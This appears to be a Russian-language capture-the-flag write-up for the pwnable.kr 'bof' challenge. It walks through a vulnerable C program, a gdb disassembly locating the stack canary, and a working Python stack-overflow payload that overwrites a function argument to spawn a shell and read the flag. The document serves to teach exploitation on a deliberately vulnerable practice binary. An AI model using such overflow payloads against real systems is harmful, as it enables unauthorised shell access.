## Подготовка
Не сразу получилось подключиться, рвалось соединение при попытке выполнить `./run.sh`. Пришлось поискать возможную причину. Из найденного: главная причина в виртуалках -- конфликт или несоответствие MTU(или реже — конфликт IP/маршрутизации в режиме NAT).
- По умолчанию на `eth0` стоит MTU = `1500` байт(проверяем через `ip a`)
- VPN/мобильный интернет/некоторые версии роутера провейдера могут привести к тому, что размер пакетов, с учётом заголовка, превысит допустимый лимит канала. В итоге мелкие пакеты(пинг, DNS) проходят, а более тяжелые TCP-сессии(передача данных или загрузка пакетов) зависают и обрываются.
Итог:
``` Shell
sudo ip link set dev eth0 mtu 1400
./run.sh
```
И всё заработало!
## Решение
В `readme` ничего нового нет, поэтому сразу смотрит на файлы. 
**`bof.c`**
``` C
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
void func(int key){
    char overflowme[32];
    printf("overflow me : ");
    gets(overflowme);   // smash me!
    if(key == 0xcafebabe){
        setregid(getegid(), getegid());
        system("/bin/sh");
    }
    else{
        printf("Nah..\n");
    }
}
int main(int argc, char* argv[]){
    func(0xdeadbeef);
    return 0;
}
```
Оукей. Задача о переполнении, и тут же мы видим, что передаётся в локальную функцию аргумент, который, судя по `if-else` должен магическим образом трансформироваться. Вспоминаем, что локальные переменные, равно как и аргументы функции, хранятся в стеке. А теперь снова минутка занудства. 
1. Стек растет сверху вниз(от старших адресов памяти к младшим, т.е. от `0xffffd050` к `0xffffd000`).
2. Данные в массив пишутся снизу вверх (от младших адресов к старшим — индекс `[0]`, потом `[1]`, `[2]` и так далее). Поэтому строка `char overflowme[32];` тут играет ключевую роль. Если б это был *указатель*, то по факту в стеке лежал бы только адрес памяти в heap, что нам совсем неинтересно.
Отсюда мы и получаем "парадокс". Локальный массив будет лежать ниже по стеку чем аргументы функции, но если мы туда засунем много лишних данных, мы просто перетрём всё это дело. Да, заодно неплохо бы лишний раз убедиться, что бинарник таки 32-битный, мало ли(у 64-битных такой фокус не прокатит, аргумент через регистры передаётся). 
``` bash
file ./bof     
./bof: ELF 32-bit LSB pie executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=1cabd158f67491e9edb3df0219ac3a4ef165dc76, for GNU/Linux 3.2.0, not stripped
```
Итак, он 32-битный. Супер. Переходим к колдунству:
```
[ 32 байта buffer ] + [ 4 байта EBP ] + [ 4 байта RET ] + [ 4 байта arg (0xcafebabe) ]

```
Это то, что нам надо сделать, то есть затереть мусором(32+4+4=40 байт) и записать в конец константу в нужном виде(Little-Endian). Ибо, очевидно, по коду, что RET нас не интересует, как и сохранность EBP. Хочет -- пусть потом падает, главное, чтобы 
``` C
        setregid(getegid(), getegid());
        system("/bin/sh");

```
выполнить успел. Хотел так же написать всё на Си. А потом подумал ещё раз и решил, что это уже через чур. Для CLI лучше петон использовать и не умничать. Вышло что то вроде
``` Python
(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*40 + b"\xbe\xba\xfe\xca\n")'; echo "cat flag" ) | ./bof
```
для проверки на локальном бинарнике, скачанном с сайта. Всё просто: забиваем все бесполезные для нас ячейки памяти ААА... а в конце запихиваем в Little-Endian нужную нам константу из `if-else`. Да, маленькая поправка, приходится делать через `sys.stdout.buffer` иначе наш петон всё, что больше `0x7f` весело переведёт в UTF-8, чего нам не надо. Поэтому используем бинарный формат.
И вот что мы получаем:
``` Shell
overflow me : Nah..
*** stack smashing detected ***: terminated
zsh: broken pipe      ( python3 -c ; echo "cat flag"; ) | 
zsh: IOT instruction  ./bof

```
сломалось-то ладно, было ожидаемо. Но почему то `if(key == 0xcafebabe)` не сработал. Да ещё и то, что стек им видите ли поломали, успели заметить. Видимо, там завелась канарейка. Которая следит за сохранностью. 
Посему лезем в дебри gdb:
``` shell
┌──(kali㉿kali)-[~/Desktop/pwnable/bof]
└─$ gdb ./bof
GNU gdb (Debian 18.1-3) 18.1
Copyright (C) 2026 Free Software Foundation, Inc.
License GPLv3+: GNU GPL version 3 or later <http://gnu.org/licenses/gpl.html>
This is free software: you are free to change and redistribute it.
There is NO WARRANTY, to the extent permitted by law.
Type "show copying" and "show warranty" for details.
This GDB was configured as "x86_64-linux-gnu".
Type "show configuration" for configuration details.
For bug reporting instructions, please see:
<https://www.gnu.org/software/gdb/bugs/>.

┏━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┓
┃ Find the GDB manual online at:                                               ┃
┃ http://www.gnu.org/software/gdb/documentation/.                              ┃
┃ For help, type "help".                                                       ┃
┃ Type "apropos word" to search for commands related to "word".                ┃
┗━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━┛

Reading symbols from ./bof...
(No debugging symbols found in ./bof)
(gdb) set disassembly-flavor intel
(gdb) disassemble func
Dump of assembler code for function func:
   0x000011fd <+0>:     push   ebp
   0x000011fe <+1>:     mov    ebp,esp
   0x00001200 <+3>:     push   esi
   0x00001201 <+4>:     push   ebx
   0x00001202 <+5>:     sub    esp,0x30
   0x00001205 <+8>:     call   0x1100 <__x86.get_pc_thunk.bx>
   0x0000120a <+13>:    add    ebx,0x2df6
   0x00001210 <+19>:    mov    eax,gs:0x14
   0x00001216 <+25>:    mov    DWORD PTR [ebp-0xc],eax
   0x00001219 <+28>:    xor    eax,eax
   0x0000121b <+30>:    sub    esp,0xc
   0x0000121e <+33>:    lea    eax,[ebx-0x1ff8]
   0x00001224 <+39>:    push   eax
   0x00001225 <+40>:    call   0x1050 <printf@plt>
   0x0000122a <+45>:    add    esp,0x10
   0x0000122d <+48>:    sub    esp,0xc
   0x00001230 <+51>:    lea    eax,[ebp-0x2c]
   0x00001233 <+54>:    push   eax
   0x00001234 <+55>:    call   0x1060 <gets@plt>
   0x00001239 <+60>:    add    esp,0x10
   0x0000123c <+63>:    cmp    DWORD PTR [ebp+0x8],0xcafebabe
   0x00001243 <+70>:    jne    0x1272 <func+117>
   0x00001245 <+72>:    call   0x1080 <getegid@plt>
   0x0000124a <+77>:    mov    esi,eax
   0x0000124c <+79>:    call   0x1080 <getegid@plt>
   0x00001251 <+84>:    sub    esp,0x8
   0x00001254 <+87>:    push   esi
   0x00001255 <+88>:    push   eax
   0x00001256 <+89>:    call   0x10b0 <setregid@plt>

```
Супер. Стало гораздо понятнее. Теперь из этой живописи ушедших цивилизаций нас интересует 
`call   0x1060 <gets@plt>` в первую очередь. Который очень похож на вызов `gets()` в нашем исходнике. А перед ним мы видим как запихиваем в стек `eax` предварительно сделав `lea    eax,[ebp-0x2c]`. То есть, мы положили в стек перед вызовом функции чтения с клавиатуры адрес нашего массива `overflowme`. Правда, у нас там `0x20` элементов, поэтому ничего у нас и не вышло. Вот и расхождение. В принципе, этого уже достаточно, нам всего лишь надо заменить в петон-коде `*40` на `*52`, но я продолжу нудеть. Посмотрим на код:
``` assembler
   0x000011fd <+0>:     push   ebp
   0x000011fe <+1>:     mov    ebp,esp
   ; тут мы запихиваем esi и ebx в стек, на 32-битах это даёт нам смещение 0x8 от ebp
   0x00001200 <+3>:     push   esi
   0x00001201 <+4>:     push   ebx
   ; это указатель всего стека, а не нашего массива
   0x00001202 <+5>:     sub    esp,0x30
   0x00001205 <+8>:     call   0x1100 <__x86.get_pc_thunk.bx>
   0x0000120a <+13>:    add    ebx,0x2df6
   ; вот она, птичка
   0x00001210 <+19>:    mov    eax,gs:0x14
   ; а вот и ответ. В ebp-0xc у нас она теперь и живёт. то есть, разница между ebp и концом нашего массива составляет 0xc
   0x00001216 <+25>:    mov    DWORD PTR [ebp-0xc],eax

```
Небольшая ремарка: птичку мы определили по связке 32-бита+линукс+gs:0x14 и по финалу:
``` assembler
   0x00001285 <+136>:   mov    eax,DWORD PTR [ebp-0xc]
   0x00001288 <+139>:   sub    eax,DWORD PTR gs:0x14
   ; лезем в секретное хранилище и сравниваем, если что не то, то падаем
   0x0000128f <+146>:   je     0x1296 <func+153>
   0x00001291 <+148>:   call   0x12e0 <__stack_chk_fail_local>

```
поэтому в нашем случае, схема должна выглядеть так:
```
[ 32 байта buffer ] + [ 12 байт служебной информации(esi+ebx+канарейка) ] + [ 4 байта EBP ] + [ 4 байта RET ] + [ 4 байта arg (0xcafebabe) ]

```
и финальный код:
``` Python
(python3 -c 'import sys; sys.stdout.buffer.write(b"A"*52 + b"\xbe\xba\xfe\xca\n")'; echo "cat flag" ) | ./bof
```
что даёт нам результ:
``` shell
┌──(kali㉿kali)-[~/Desktop/pwnable/bof]
└─$ (python3 -c 'import sys; sys.stdout.buffer.write(b"A"*52 + b"\xbe\xba\xfe\xca\n")'; echo "cat flag" ) | ./bof
flag{this_is_a_dummy_flag}
*** stack smashing detected ***: terminated
zsh: done             ( python3 -c ; echo "cat flag"; ) | 
zsh: IOT instruction  ./bof

```
флаг кривой(прямому на локальной машине делать нечего). Но сама проверка пройдена, поэтому смело можно подставлять вместо локальной машины те самые заветные `nc pwnable.kr 10003`, а я на этом закончу и сохраню интригу...


